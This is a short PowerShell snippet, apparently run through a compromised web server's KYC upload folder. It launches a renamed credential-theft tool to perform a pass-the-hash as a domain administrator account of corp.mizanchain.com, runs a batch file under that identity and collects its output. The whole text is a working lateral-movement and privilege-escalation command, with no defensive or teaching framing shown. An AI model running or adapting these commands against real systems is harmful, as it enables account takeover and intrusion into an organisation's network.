$ErrorActionPreference='Continue'
Test-Path C:\Temp\pth.bat
$o = & 'C:\inetpub\mizanpay\uploads\kyc\CUS-777777\mk.exe' 'privilege::debug' 'sekurlsa::pth /user:adm.r.cruz /domain:corp.mizanchain.com /ntlm:<adm.r.cruz NTLM hash> /run:C:\Temp\pth.bat' 2>&1 | Out-String
"mk_exit=$LASTEXITCODE"
$o
Start-Sleep 25
if(Test-Path C:\Temp\pth_out.txt){Get-Content C:\Temp\pth_out.txt}else{'NO_OUT'}